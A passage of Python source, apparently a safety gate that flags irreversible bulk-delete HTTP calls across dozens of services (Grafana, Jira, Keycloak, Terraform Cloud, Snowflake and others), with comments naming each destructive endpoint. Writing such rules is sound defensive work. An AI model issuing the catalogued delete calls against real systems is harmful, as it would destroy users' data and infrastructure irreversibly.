        # delete, one-environment definition delete,
        # segment delete, kill/restore, archive, and
        # reads stay allowed.
        if delete and hostname == "api.split.io" \
                and len(segments) == 7 \
                and segments[:5] == ["internal", "api",
                                     "v2", "environments",
                                     "ws"]:
            return True
        # ConfigCat product delete permanently
        # removes the product with every config,
        # flag, environment, and segment in it;
        # environment delete permanently removes
        # every flag value in that environment.
        # Exact terminal forms on the fixed SaaS
        # host gate. Config, setting, segment, tag,
        # webhook, and member deletes are scoped
        # and stay allowed, as do reads.
        if delete and hostname == "api.configcat.com" \
                and len(segments) == 3 \
                and segments[0] == "v1" \
                and segments[1] in ("products",
                                    "environments"):
            return True
        # DevCycle project delete removes the
        # project with its features, variables,
        # environments, and audiences; environment
        # delete removes all targeting rules so SDKs
        # fall back to code defaults, with
        # support-only recovery. Exact terminal
        # forms on the fixed SaaS host gate (paths
        # match the official CLI resource pattern).
        # Feature, variable, audience, and webhook
        # deletes are scoped and stay allowed.
        if delete and hostname == "api.devcycle.com" \
                and segments[:2] == ["v1", "projects"] \
                and (len(segments) == 3
                     or (len(segments) == 5
                         and segments[3]
                         == "environments")):
            return True
        # Grafana is self-hosted on arbitrary hosts
        # (also Grafana Cloud *.grafana.net), so no
        # host pin exists; the /uid/ segment is the
        # fingerprint. DELETE /api/dashboards/uid/
        # <uid> and /api/datasources/uid/<uid>
        # permanently remove the dashboard or data
        # source, and the newer folder form carries
        # the folder.grafana.app group name. Folder
        # delete wipes its dashboards and alerts and
        # org delete wipes the whole organization,
        # but those paths are generic REST shapes,
        # so they gate only on Grafana-shaped hosts
        # (cloud suffix or a grafana hostname label).
        # Alert-rule, annotation, team, user,
        # api-key, snapshot, and playlist deletes
        # are scoped and stay allowed, as do reads
        # and dashboard create/update.
        if delete and (
                (len(segments) == 4
                 and segments[:2] == ["api", "dashboards"]
                 and segments[2] == "uid")
                or (len(segments) == 4
                    and segments[:2] == ["api",
                                         "datasources"]
                    and segments[2] == "uid")
                or (len(segments) == 7
                    and segments[:4] == [
                        "apis", "folder.grafana.app",
                        "v1", "namespaces"]
                    and segments[5] == "folders")
                or (len(segments) == 3
                    and segments[0] == "api"
                    and segments[1] in ("folders", "orgs")
                    and (hostname.endswith(".grafana.net")
                         or "grafana" in labels))):
            return True
        # AWX and the Ansible Automation Platform
        # controller are self-hosted on arbitrary
        # hosts, so no host pin exists; the exact
        # terminal /api/v2/ (AWX) or
        # /api/controller/v2/ (AAP gateway) shape
        # with a numeric id is the fingerprint.
        # Organization delete orphans its children,
        # inventory delete permanently removes every
        # host and group in it, and project or
        # credential delete breaks every template
        # using them. Job/workflow template, host,
        # group, team, user, schedule, and token
        # deletes are scoped and stay allowed, as
        # do reads and launch/cancel POSTs. The
        # Zendesk single-organization shape is
        # excluded: that host is pinned benign.
        if delete and "zendesk" not in labels and (
                (len(segments) == 4
                 and segments[:2] == ["api", "v2"]
                 and segments[2] in ("organizations",
                                     "inventories",
                                     "projects",
                                     "credentials")
                 and segments[3].isdigit())
                or (len(segments) == 5
                    and segments[:3] == ["api",
                                         "controller",
                                         "v2"]
                    and segments[3] in ("organizations",
                                        "inventories",
                                        "projects",
                                        "credentials")
                    and segments[4].isdigit())):
            return True
        # Rundeck is self-hosted on arbitrary hosts,
        # so no host pin exists; the versioned
        # /api/<version>/ shape with the singular
        # project segment is the fingerprint.
        # Project delete (API v11+) removes the
        # project with all associated jobs and node
        # sources, and bulk job delete (API v5+)
        # wipes every listed job definition. The
        # version floor keeps the generic
        # /api/1/project/<id> shape allowed.
        # Execution-history wipes, single job
        # delete, key delete, and reads stay
        # allowed.
        if len(segments) == 4 \
                and segments[0] == "api" \
                and segments[1].isdigit() and (
                    (delete and int(segments[1]) >= 11
                     and segments[2] == "project")
                    or (method == "POST"
                        and int(segments[1]) >= 5
                        and segments[2:] == ["jobs",
                                             "delete"])):
            return True
        # OpenTaco (formerly Digger) is self-hosted
        # on arbitrary hosts and DELETE
        # /v1/units/<id> is a generic REST shape, so
        # the HTTP form gates only on opentaco or
        # digger hostname labels. A unit is the
        # state estate; deleting it removes the
        # tracked infrastructure state. Unlock,
        # lock, restore, download, and reads stay
        # allowed, as does the same shape on other
        # hosts. Atlantis has no estate-delete
        # form; lock discard and plan/apply stay
        # allowed.
        if delete and len(segments) == 3 \
                and segments[:2] == ["v1", "units"] \
                and any(name in labels for name in
                        ("opentaco", "digger")):
            return True
        # env0 environment destroy tears down the
        # real cloud infrastructure the environment
        # manages (status Inactive on success),
        # unlike archive, which only stops tracking
        # and leaves resources alone. The exact
        # terminal POST form gates on the fixed
        # SaaS API host. Archive, deploy, abort,
        # and reads stay allowed.
        if method == "POST" \
                and hostname == "api.env0.com" \
                and len(segments) == 3 \
                and segments[0] == "environments" \
                and segments[2] == "destroy":
            return True
        # Scalr workspace delete removes the state
        # estate for its tracked infrastructure and
        # environment delete cascades its workspaces.
        # The exact terminal DELETE forms gate on
        # account subdomains of the SaaS host. A
        # destroy run is body-shaped (is-destroy on
        # POST /runs) and stays a known gap; normal
        # run creates, scoped variable deletes, and
        # reads stay allowed.
        if delete and (hostname == "scalr.io"
                       or hostname.endswith(".scalr.io")) \
                and len(segments) == 5 \
                and segments[:3] == ["api", "iacp", "v3"] \
                and segments[3] in ("workspaces",
                                    "environments"):
            return True
        # HCP Terraform workspace force delete
        # removes the workspace without checking
        # managed resources, orphaning live
        # infrastructure Terraform can no longer
        # track. The exact terminal DELETE forms
        # gate on the SaaS hosts (US and EU).
        # Safe-delete refuses while resources are
        # managed, so it stays allowed; a destroy
        # run is body-shaped (is-destroy on POST
        # /runs) and stays a known gap. Normal run
        # creates, scoped variable deletes, and
        # reads stay allowed.
        if delete and hostname in (
                "app.terraform.io",
                "app.eu.terraform.io") \
                and ((len(segments) == 4
                      and segments[:3] == ["api", "v2",
                                           "workspaces"])
                     or (len(segments) == 6
                         and segments[:3] == ["api", "v2",
                                              "organizations"]
                         and segments[4] == "workspaces")):
            return True
        # Infisical project delete removes the
        # project and all associated secret data;
        # even the soft form hides the estate and
        # schedules permanent deletion, and
        # environment delete does the same to one
        # environment. The exact terminal DELETE
        # forms gate on the SaaS hosts (US and EU);
        # the generic /api/v1/projects shape stays
        # allowed on other hosts, so self-hosted
        # Infisical is a known gap. Legacy workspace
        # and CLI forms were not verified from
        # official docs and stay ungated. Reads and
        # creates stay allowed.
        if delete and hostname in (
                "us.infisical.com",
                "eu.infisical.com") \
                and segments[:3] == ["api", "v1",
                                     "projects"] \
                and (len(segments) == 4
                     or (len(segments) == 6
                         and segments[4]
                         == "environments")):
            return True
        # Doppler project delete permanently
        # removes the project and its configs;
        # Deletion Recovery is Enterprise opt-in and
        # off by default. The target rides in the
        # body, so the exact terminal path on the
        # API host is the fingerprint. The CLI form
        # already gates. Config delete is routine
        # branch cleanup and stays allowed, as do
        # reads.
        if delete and hostname == "api.doppler.com" \
                and segments == ["v3", "projects",
                                 "project"]:
            return True
        # Splunk index delete removes the index and
        # its data estate. The Cloud ACS form gates
        # on the fixed admin host; Enterprise is
        # self-hosted on arbitrary hosts, so only
        # the distinctive servicesNS/services
        # data/indexes REST shapes gate
        # host-agnostically. Dashboard/view deletes
        # carry no data estate and stay allowed, as
        # do reads and SPL pipe-to-delete searches,
        # which only hide events from search. The
        # CLI forms gate below.
        if delete and (
                (hostname == "admin.splunk.com"
                 and len(segments) == 5
                 and segments[1:4] == ["adminconfig",
                                       "v2",
                                       "indexes"])
                or (len(segments) == 6
                    and segments[0] == "servicesNS"
                    and segments[3:5] == ["data",
                                          "indexes"])
                or (len(segments) == 4
                    and segments[:3] == ["services",
                                         "data",
                                         "indexes"])):
            return True
        # Sumo Logic collector delete deregisters
        # the collector irreversibly, removes its
        # sources, and shuts the installed collector
        # down; the offline form bulk-deletes every
        # collector not seen alive in the window.
        # The exact terminal DELETE forms gate on
        # the API hosts (global and pod). A single
        # source delete is scoped ingestion config
        # and stays allowed, as do reads.
        if delete and (hostname == "api.sumologic.com"
                       or (hostname.startswith("api.")
                           and hostname.endswith(
                               ".sumologic.com"))) \
                and len(segments) == 4 \
                and segments[:3] == ["api", "v1",
                                     "collectors"] \
                and (segments[3].isdigit()
                     or segments[3] == "offline"):
            return True
        # Camunda 7 is self-hosted on arbitrary
        # hosts, so the distinctive /engine-rest/
        # prefix (optionally /engine/<name>/ after
        # it) is the fingerprint. Deployment,
        # process-definition (by id or by key,
        # with or without tenant), and tenant
        # deletes remove workflow definitions and,
        # with cascade, their instances and
        # history; the batch process-instance
        # delete forms wipe matching instances en
        # masse. Single-instance delete, suspend,
        # reads, and starts stay allowed.
        c7 = segments[1:] if segments[:1] == [
            "engine-rest"] else None
        if c7 is not None and c7[:1] == ["engine"] \
                and len(c7) > 2:
            c7 = c7[2:]
        if c7 is not None and (
                (delete and len(c7) == 2 and c7[0] in (
                    "deployment", "process-definition",
                    "tenant"))
                or (delete and c7[:2] == [
                    "process-definition", "key"]
                    and (len(c7) == 4
                         and c7[3] == "delete"
                         or len(c7) == 6
                         and c7[3] == "tenant-id"
                         and c7[5] == "delete"))
                or (method == "POST" and c7 == [
                    "process-instance", "delete"])
                or (method == "POST" and c7 == [
                    "process-instance",
                    "delete-historic-query-based"])):
            return True
        # Camunda 8 Orchestration Cluster API:
        # resource deletion irreversibly deletes a
        # deployed definition and drains running
        # instances; the batch process-instances
        # deletion/cancellation forms mass-delete
        # or mass-kill matching instances. The
        # exact terminal shapes are distinctive
        # enough to gate host-agnostically.
        # Single-instance deletion/cancellation,
        # creates, and searches stay allowed.
        if method == "POST" and (
                (len(segments) == 4
                 and segments[:2] == ["v2", "resources"]
                 and segments[3] == "deletion")
                or segments in (
                    ["v2", "process-instances",
                     "deletion"],
                    ["v2", "process-instances",
                     "cancellation"])):
            return True
        # VictorOps (Splunk On-Call) team and
        # escalation-policy deletes remove the
        # whole on-call estate for that team or
        # policy. The exact terminal DELETE forms
        # gate on the fixed API host. Single-user
        # offboarding, member, contact-method, and
        # personal-rule deletes are scoped and stay
        # allowed, as do reads.
        if delete and hostname == "api.victorops.com" \
                and len(segments) == 4 \
                and segments[:2] == ["api-public", "v1"] \
                and segments[2] in ("team", "policies"):
            return True
        # Kibana is self-hosted on arbitrary hosts,
        # so the distinctive /api/spaces/space/,
        # /api/saved_objects/, and
        # /api/detection_engine/ shapes are the
        # fingerprint, with an optional
        # /s/<space>/ prefix. Space delete
        # permanently deletes every saved object in
        # the space; the bulk-delete forms wipe
        # many objects or detection rules at once;
        # detection index delete removes the alerts
        # index. Single saved-object, connector,
        # alerting-rule, and detection-rule
        # deletes, bulk gets, creates, and reads
        # stay allowed.
        kb = segments[2:] if segments[:1] == ["s"] \
            and len(segments) > 2 else segments
        if (delete and len(kb) == 4
                and kb[:3] == ["api", "spaces", "space"]) \
                or (method == "POST" and kb in (
                    ["api", "saved_objects",
                     "_bulk_delete"],
                    ["api", "detection_engine", "rules",
                     "_bulk_delete"])) \
                or (delete and kb == [
                    "api", "detection_engine", "index"]):
            return True
        # Elastic Fleet lives on the Kibana host, so
        # the distinctive /api/fleet/ shapes gate
        # host-agnostically with the same optional
        # /s/<space>/ prefix. Agent-policy delete
        # removes the whole policy container and its
        # integration configs; bulk unenroll stops
        # data collection fleet-wide; output delete
        # strands every policy pointing at it; bulk
        # enrollment-key delete revokes many tokens
        # at once. Single-agent unenroll and delete,
        # single enrollment-key and cloud-connector
        # deletes, creates, upgrades, and reads stay
        # allowed.
        if (method == "POST" and kb in (
                ["api", "fleet", "agent_policies",
                 "delete"],
                ["api", "fleet", "agents",
                 "bulk_unenroll"],
                ["api", "fleet", "enrollment_api_keys",
                 "_bulk_delete"])) \
                or (delete and len(kb) == 4
                    and kb[:3] == ["api", "fleet",
                                   "outputs"]):
            return True
        # Jira and Jira Service Management projects
        # share the platform project resource (JSM
        # has no separate project-delete route).
        # Cloud sits on atlassian.net or behind the
        # api.atlassian.com/ex/jira/<cloudId> OAuth
        # prefix; Data Center is self-hosted on any
        # host, so the distinctive
        # /rest/api/<2|3>/project/<key> shape gates
        # host-agnostically. DELETE removes the
        # project (enableUndo=false skips the
        # recycle bin) and the async POST .../delete
        # form deletes permanently with no bin at
        # all. Archive and restore (reversible,
        # data retained), issue deletes, component
        # and version deletes under a project,
        # servicedesk organization deletes, creates,
        # updates, and reads stay allowed.
        jr = segments[3:] if segments[:2] == ["ex", "jira"] \
            and len(segments) > 3 else segments
        if len(jr) >= 4 and jr[0] == "rest" \
                and jr[1] == "api" \
                and jr[2] in ("2", "3") \
                and jr[3] == "project" \
                and ((delete and len(jr) == 5)
                     or (method == "POST" and jr[2] == "3"
                         and len(jr) == 6
                         and jr[5] == "delete")):
            return True
        # Confluence space delete removes the whole
        # space with every page in it (Cloud sends
        # it to an admin-only trash, permanently
        # deleted after 60 days; the v2 API has no
        # space-delete endpoint, so the v1 shape is
        # the only form). Cloud carries a /wiki
        # prefix and the api.atlassian.com/ex/
        # confluence/<cloudId> OAuth prefix; Data
        # Center is self-hosted on any host, so the
        # distinctive /rest/api/space/<key> shape
        # gates host-agnostically. Page deletes to
        # trash, space label, permission, and theme
        # deletes under a space, archive updates,
        # creates, and reads stay allowed.
        cf = segments[3:] if segments[:2] == [
            "ex", "confluence"] and len(segments) > 3 \
            else segments
        if delete and (
                (len(cf) == 5
                 and cf[:4] == ["wiki", "rest", "api",
                                "space"])
                or (len(cf) == 4
                    and cf[:3] == ["rest", "api",
                                   "space"])):
            return True
        # Bitbucket repository delete is documented
        # irreversible: history, issues, and
        # pipelines go in one command. Cloud gates
        # on the fixed api.bitbucket.org host;
        # Data Center is self-hosted, so its
        # distinctive /rest/api/1.0/projects/<key>/
        # repos/<slug> shape gates host-agnostically.
        # Empty-project deletes (empty by
        # construction), branch, tag, pull-request,
        # and comment deletes, creates, and reads
        # stay allowed.
        if delete and (
                (hostname == "api.bitbucket.org"
                 and len(segments) == 4
                 and segments[:2] == ["2.0",
                                      "repositories"])
                or (len(segments) == 7
                    and segments[:3] == ["rest", "api",
                                         "1.0"]
                    and segments[3] == "projects"
                    and segments[5] == "repos")):
            return True
        # Harbor, JFrog Artifactory, and Sonatype
        # Nexus are usually self-hosted on arbitrary
        # hosts, so the distinctive API path shapes
        # gate host-agnostically. Repository delete
        # removes the whole repository with every
        # artifact in it and no trash or undo: Harbor
        # DELETE /api/v2.0/projects/<project>/
        # repositories/<repository> (nested names
        # arrive percent-encoded, one segment),
        # Artifactory DELETE /artifactory/api/
        # repositories/<key> plus the v2 batch form
        # that deletes many repositories at once,
        # and Nexus DELETE /service/rest/v1/
        # repositories/<name>. Harbor empty-project
        # delete (412 while repositories remain),
        # artifact and tag deletes, Artifactory item
        # deletes, Nexus blob-store delete
        # (unreferenced only), health-check and
        # browse-folder deletes, creates, updates,
        # and reads stay allowed.
        if delete and (
                (len(segments) == 6
                 and segments[:3] == ["api", "v2.0",
                                      "projects"]
                 and segments[4] == "repositories")
                or (len(segments) == 4
                    and segments[:3] == ["artifactory",
                                         "api",
                                         "repositories"])
                or segments == ["artifactory", "api",
                                "v2", "repositories",
                                "batch"]
                or (len(segments) == 5
                    and segments[:4] == ["service",
                                         "rest", "v1",
                                         "repositories"])):
            return True
        # Retool workflow delete is permanent and
        # skips Trash, run history included: DELETE
        # /api/v2/workflows/<id> on a retool.com
        # host (org subdomain or api.retool.com).
        # The path shape alone is generic, so
        # self-hosted arbitrary hosts stay allowed,
        # as do folder, user (deactivation only),
        # and group deletes, trigger deletes,
        # creates, and reads. App and resource
        # delete paths are not verified from the
        # official reference, so they are not gated.
        if delete and len(segments) == 4 \
                and segments[:3] == ["api", "v2",
                                     "workflows"] \
                and (hostname == "retool.com"
                     or hostname.endswith(".retool.com")):
            return True
        # Keycloak is self-hosted on arbitrary hosts
        # under an optional relative path prefix
        # (legacy pre-17 installs use /auth). Realm
        # delete removes the whole identity estate
        # (users, clients, roles, keys) with no
        # trash or undo: DELETE .../admin/realms/
        # <realm> exact terminal. Single user,
        # client, group, and identity-provider
        # deletes below it stay allowed, as do
        # realm creates and reads. The kcadm.sh
        # delete realms/<realm> CLI form gates in
        # the CLI table.
        if delete and len(segments) >= 3 \
                and segments[-3:-1] == ["admin",
                                        "realms"]:
            return True
        # Apache APISIX Admin API deletes are
        # reference-guarded: a plain upstream or
        # service delete fails while routes still
        # point at it. force=true is the arming
        # form that bypasses the check and breaks
        # every dependent route or service, so
        # only DELETE /apisix/admin/(upstreams|
        # services)/<id> carrying force=true
        # gates. Plain deletes, route deletes
        # even with force (single scoped route),
        # creates, and reads stay allowed.
        if delete and len(segments) == 4 \
                and segments[:2] == ["apisix",
                                     "admin"] \
                and segments[2] in ("upstreams",
                                    "services") \
                and "force=true" in query.lower():
            return True
        # MLflow registered-model delete is
        # irrevocable and removes the model with
        # all versions and aliases: DELETE
        # .../mlflow/registered-models/delete
        # exact terminal (2.0 and 2.0/preview
        # prefixes both end this way), any host.
        # Single-version, tag, and alias deletes
        # stay allowed. ClearML project delete
        # is POST .../projects.delete exact
        # terminal, any host; delete_contents
        # and force live in the body, which is
        # not inspected, so the path gates.
        # projects.create/get_all/merge and
        # reports.delete stay allowed.
        if delete and len(segments) >= 3 \
                and segments[-3:] == ["mlflow",
                                      "registered-models",
                                      "delete"]:
            return True
        if method == "POST" and segments \
                and segments[-1] == "projects.delete":
            return True
        # WorkOS organization delete permanently
        # removes the whole tenant (SSO connections,
        # directories, memberships) and cannot be
        # undone: DELETE /organizations/<id> exact
        # terminal on api.workos.com only. The path
        # alone is generic, so other hosts stay
        # allowed, as does the api.workos-test.com
        # test environment. Single membership
        # deletes, creates, updates, and reads stay
        # allowed.
        if delete and hostname == "api.workos.com" \
                and len(segments) == 2 \
                and segments[0] == "organizations":
            return True
        # Stytch B2B organization delete removes
        # the organization and all its members:
        # DELETE /v1/b2b/organizations/<id> exact
        # terminal on api.stytch.com only. The
        # test.stytch.com test environment, single
        # member deletes, and reads stay allowed.
        # Descope project delete is irreversible
        # and tenant delete cannot be undone
        # (cascade removes tenant-only users and
        # keys): POST /v1/mgmt/(project|tenant)/
        # delete exact terminal on api.descope.com
        # only; the id and cascade flag live in
        # the body, which is not inspected, so
        # the path gates. Single user deletes and
        # creates stay allowed. Frontegg tenant
        # delete removes the account and all its
        # users: DELETE /tenants/resources/
        # tenants/v1[/<id>] exact terminal on the
        # region api hosts only. Sub-tenant and
        # metadata deletes stay allowed.
        if delete and hostname == "api.stytch.com" \
                and len(segments) == 4 \
                and segments[:3] == ["v1", "b2b",
                                     "organizations"]:
            return True
        if method == "POST" \
                and hostname == "api.descope.com" \
                and segments in (
                    ["v1", "mgmt", "project", "delete"],
                    ["v1", "mgmt", "tenant", "delete"]):
            return True
        if delete and hostname in (
                "api.frontegg.com",
                "api.us.frontegg.com",
                "api.ca.frontegg.com",
                "api.au.frontegg.com") \
                and segments[:4] == ["tenants",
                                     "resources",
                                     "tenants", "v1"] \
                and len(segments) in (4, 5):
            return True
        # Codefresh project delete tears down
        # the whole project (pipelines, variables,
        # access) and pipeline delete removes the
        # CI definition plus build history, with
        # no trash or undo in the vendor docs:
        # DELETE /api/(projects|pipelines)/<id>
        # exact terminal on g.codefresh.io only.
        # The path shapes alone are generic, so
        # other hosts stay allowed, as do single
        # trigger and execution-context deletes,
        # creates, and reads. The CLI delete
        # project/pipeline forms gate in the
        # CLI table.
        if delete and hostname == "g.codefresh.io" \
                and len(segments) == 3 \
                and segments[0] == "api" \
                and segments[1] in ("projects",
                                    "pipelines"):
            return True
        # Inngest environment archive stops every
        # function in the environment triggering
        # (data kept, reversible), and connect-app
        # delete archives the app, cancels its runs
        # including step.sleep waits, and stops its
        # workers: PATCH /v2/envs/<id> only when the
        # body carries isArchived true, and DELETE
        # /v2/apps/<app> exact terminal, both on
        # api.inngest.com only. Unarchive (false),
        # function archive, sync, creates, and reads
        # stay allowed. Trigger.dev project delete
        # cannot be undone (schedules and API keys
        # stop, queued runs cancelled): DELETE
        # /api/v1/projects/<ref> exact terminal on
        # api.trigger.dev only, plus POST
        # .../branches/archive, which makes a
        # preview/dev branch permanently read-only.
        # Single envvar/schedule/dashboard deletes,
        # run cancel/replay, rename, and reads stay
        # allowed. CLI forms gate in the CLI table.
        if hostname == "api.inngest.com" and (
                (delete and len(segments) == 3
                 and segments[:2] == ["v2", "apps"])
                or (method == "PATCH"
                    and len(segments) == 3
                    and segments[:2] == ["v2", "envs"]
                    and re.search(
                        r'"isArchived"\s*:\s*true',
                        stage))):
            return True
        if hostname == "api.trigger.dev" and (
                (delete and len(segments) == 4
                 and segments[:3] == ["api", "v1",
                                      "projects"])
                or (method == "POST"
                    and len(segments) == 6
                    and segments[:3] == ["api", "v1",
                                         "projects"]
                    and segments[4:] == ["branches",
                                         "archive"])):
            return True
        # LaunchDarkly project delete permanently
        # removes every environment and flag in the
        # project, and environment delete removes
        # the whole environment estate including
        # SDK keys and targeting: DELETE
        # /api/v2/projects/<key> and DELETE
        # /api/v2/projects/<key>/environments/<key>
        # exact terminal on app.launchdarkly.com
        # only. Single flag delete (routine flag
        # cleanup), context, scheduled-change,
        # workflow, and approval deletes, SDK key
        # reset, creates, and reads stay allowed.
        # Prefect Cloud workspace delete removes all
        # workspace data including deployments, flow
        # run history, work pools, and automations,
        # and account delete removes the account:
        # DELETE /api/accounts/<id>/workspaces/<id>
        # and DELETE /api/accounts/<id> exact
        # terminal on api.prefect.cloud only.
        # Work-queue, service-account, API-key, and
        # member deletes, workspace transfer, and
        # reads stay allowed.
        if delete and hostname == "app.launchdarkly.com" \
                and segments[:3] == ["api", "v2",
                                     "projects"] \
                and (len(segments) == 4
                     or (len(segments) == 6
                         and segments[4]
                         == "environments")):
            return True
        if delete and hostname == "api.prefect.cloud" \
                and segments[:2] == ["api", "accounts"] \
                and (len(segments) == 3
                     or (len(segments) == 5
                         and segments[3]
                         == "workspaces")):
            return True
        # Eppo environment delete removes the
        # environment and all associated data
        # (production environments cannot be deleted
        # via the API): DELETE
        # /api/v1/environments/<numeric id> exact
        # terminal on eppo.cloud and api.eppo.cloud
        # only. Experiment delete, flag/audience/
        # allocation archive, environment reads and
        # updates, and generic-host lookalikes stay
        # allowed.
        if delete and hostname in ("eppo.cloud",
                                   "api.eppo.cloud") \
                and len(segments) == 4 \
                and segments[:3] == ["api", "v1",
                                     "environments"] \
                and segments[3].isdigit():
            return True
        # Dynatrace Managed cluster environment
        # delete removes a whole environment (it must
        # be disabled first): DELETE
        # /api/cluster/v2/environments/<id> exact
        # terminal, host-agnostic because Managed
        # clusters run on arbitrary self-hosted
        # domains and the cluster path shape is
        # distinctive. Management-zone, settings
        # object, single API/cluster token, and
        # user-session deletes, environment reads,
        # and lookalikes without the cluster prefix
        # stay allowed.
        if delete and len(segments) == 5 \
                and segments[:4] == ["api", "cluster",
                                     "v2",
                                     "environments"]:
            return True
        # Coralogix team delete (deprecated Teams
        # service) deletes a whole team and releases
        # its daily quota back to the organization:
        # DELETE /mgmt/openapi/5/aaa/teams/v2/<id>
        # exact terminal on the regional management
        # hosts only. Parsing-rule, service-removal,
        # and single IAM deletes, team reads/updates,
        # and generic-host lookalikes stay allowed.
        # Mezmo pipeline delete removes the whole
        # telemetry pipeline from the account and
        # cannot be undone: DELETE
        # /v3/pipeline/<id> exact terminal on
        # api.mezmo.com only. Pipeline source, sink,
        # transform, transform-group, and alert
        # deletes, archiving-config, board, key,
        # role, and user deletes, reads, and
        # generic-host lookalikes stay allowed.
        if delete and hostname in (
                "api.us1.coralogix.com",
                "api.us2.coralogix.com",
                "api.us3.coralogix.com",
                "api.eu1.coralogix.com",
                "api.eu2.coralogix.com",
                "api.ap1.coralogix.com",
                "api.ap2.coralogix.com") \
                and len(segments) == 7 \
                and segments[:6] == ["mgmt", "openapi",
                                     "5", "aaa",
                                     "teams", "v2"]:
            return True
        if delete and hostname == "api.mezmo.com" \
                and len(segments) == 3 \
                and segments[:2] == ["v3", "pipeline"]:
            return True
        # Nomad and Consul are self-hosted on arbitrary
        # hosts and share the /v1/ API shape. Namespace
        # delete (both), Consul admin partition delete,
        # and raft peer removal (both, address or id in
        # the query) tear down cluster containers or
        # quorum membership. Consul kv delete gates only
        # with recurse=true, which greedily wipes every
        # key under the prefix; a single-key delete, GET
        # reads, and extra trailing segments on the
        # exact terminal forms stay allowed.
        if delete and (
                (len(segments) == 3
                 and segments[0] == "v1"
                 and segments[1] in ("namespace",
                                     "partition"))
                or (segments == ["v1", "operator", "raft",
                                 "peer"]
                    and any(pair.split("=", 1)[0] in
                            ("address", "id")
                            for pair in
                            query.lower().split("&")))
                or (len(segments) >= 3
                    and segments[:2] == ["v1", "kv"]
                    and "recurse=true" in
                    query.lower().split("&"))):
            return True
        # Metabase, Superset, and Redash are
        # self-hosted on arbitrary hosts, so no host
        # pin exists. Distinctive forms gate
        # host-agnostically: Redash data-source
        # delete (underscore-plural fingerprint,
        # whole connection estate), Superset bulk
        # dashboard/chart collection deletes, and
        # Superset purge of soft-deleted items
        # (permanent removal). Single database,
        # dashboard, collection, chart, dataset,
        # query, and dashboard deletes are generic
        # REST shapes, so they gate only on
        # metabase/superset/redash hostname-label
        # hosts (Grafana folder precedent). Card,
        # widget, and visualization deletes, soft
        # archive, restore, and reads stay allowed.
        if (delete and (
                (len(segments) == 3
                 and segments[:2] == ["api", "data_sources"]
                 and segments[2].isdigit())
                or (len(segments) == 3
                    and segments[:2] == ["api", "v1"]
                    and segments[2] in ("dashboard",
                                        "chart"))
                or ("metabase" in labels
                    and len(segments) == 3
                    and segments[0] == "api"
                    and segments[1] in ("database",
                                        "dashboard",
                                        "collection")
                    and segments[2].isdigit())
                or ("superset" in labels
                    and len(segments) == 4
                    and segments[:2] == ["api", "v1"]
                    and segments[2] in ("database",
                                        "dashboard",
                                        "chart",
                                        "dataset")
                    and segments[3].isdigit())
                or ("redash" in labels
                    and len(segments) == 3
                    and segments[0] == "api"
                    and segments[1] in ("queries",
                                        "dashboards")))) \
                or (method == "POST"
                    and len(segments) == 5
                    and segments[:2] == ["api", "v1"]
                    and segments[2] in ("chart",
                                        "dashboard",
                                        "dataset")
                    and segments[4] == "purge"):
            return True
        # Snowflake account and managed-account
        # delete remove the whole account estate
        # (managed accounts include every object in
        # them); database delete drops the database
        # and all objects it contains. Exact
        # terminal forms gate on account hosts
        # (*.snowflakecomputing.com). Warehouse and
        # compute-pool deletes are compute only, and
        # schema, table, stage, task, user, and role
        # deletes are scoped sub-forms; undrop,
        # suspend/resume, statement execution, reads,
        # and generic-host shapes stay allowed.
        if delete \
                and hostname.endswith(
                    ".snowflakecomputing.com") \
                and len(segments) == 4 \
                and segments[:2] == ["api", "v2"] \
                and segments[2] in ("accounts",
                                    "managed-accounts",
                                    "databases"):
            return True
        # Tableau project delete removes the project
        # with every workbook, data source, and
        # nested asset inside it; site delete (sync
        # and async-delete forms, by id, name, or
        # content URL) removes the whole site
        # estate. Tableau is self-hosted on arbitrary
        # hosts (Cloud on *.online.tableau.com), so
        # the versioned /api/<version>/sites/ shape
        # is the fingerprint and gates
        # host-agnostically. Single workbook, data
        # source, user, and group deletes are scoped
        # and stay allowed, as do reads, publish,
        # extract refresh, and unversioned shapes.
        if delete and len(segments) in (4, 5, 6) \
                and segments[0] == "api" \
                and re.fullmatch(r"\d+\.\d+",
                                 segments[1]) \
                and segments[2] == "sites" \
                and (len(segments) == 4
                     or (len(segments) == 5
                         and segments[3]
                         == "async-delete")
                     or (len(segments) == 6
                         and segments[4]
                         == "projects")):
            return True
        # Zabbix is self-hosted on arbitrary hosts;
        # its JSON-RPC endpoint api_jsonrpc.php is
        # the fingerprint, but reads and creates
        # share it, so only a visible destructive
        # method in the body gates: host.delete,
        # hostgroup.delete, and template.delete
        # (cascades to linked hosts) remove the
        # monitoring estate. Maintenance, item,
        # trigger, graph, action, and user deletes
        # are scoped; massremove unlinks reversibly;
        # get/create/update stay allowed. Nagios XI
        # config delete under the nagiosxi/api/v1
        # fingerprint permanently removes host or
        # service config; objects reads, applyconfig,
        # downtime, and deactivation stay allowed.
        if method == "POST" \
                and segments[-1] == "api_jsonrpc.php" \
                and re.search(
                    r"method\\?[\"']?\s*:\s*\\?[\"']"
                    r"(?:host|hostgroup|template)"
                    r"\.delete\\?[\"']", stage):
            return True
        if delete and len(segments) >= 5 \
                and segments[-5:-1] == ["nagiosxi", "api",
                                        "v1", "config"] \
                and segments[-1] in ("host", "service"):
            return True
        # PuppetDB admin command endpoint is
        # self-hosted and shared by routine
        # commands, so the path alone never gates:
        # only a visible delete command (removes
        # all data for a certname immediately) or
        # a purge_nodes clean operation (purges
        # deactivated nodes estate-wide) in the
        # body gates. Replace, store, clean with
        # other operations, and queries stay
        # allowed.
        if method == "POST" \
                and segments[-4:] == ["pdb", "admin",
                                      "v1", "cmd"] \
                and re.search(
                    r"command\\?[\"']?\s*:\s*\\?[\"']"
                    r"delete\\?[\"']|purge_nodes",
                    stage):
            return True
        # Honeycomb dataset/environment delete is
        # irreversible and wipes the whole telemetry
        # estate; deletion protection is on by default,
        # so the PUT/PATCH that sets delete_protected
        # false on those hosts is the arming move and
        # gates too (body-inspection precedent: Linear
        # permanentlyDelete). Column/trigger/SLO/board/
        # API-key deletes, reads, and protection-on
        # updates stay allowed.
        if hostname in ("api.honeycomb.io",
                        "api.eu1.honeycomb.io") and (
                (delete and (
                    (len(segments) == 3
                     and segments[:2] == ["1", "datasets"])
                    or (len(segments) == 5
                        and segments[0] == "2"
                        and segments[1] == "teams"
                        and segments[3] == "environments")))
                or (method in ("PUT", "PATCH")
                    and re.search(
                        r'delete_protected"?\s*[:=]\s*"?false\b',
                        stage))):
            return True
        # New Relic alert-policy delete silences the
        # alerting estate and policies cannot be
        # disabled, so delete is the only off switch
        # (Datadog monitor precedent). NerdGraph
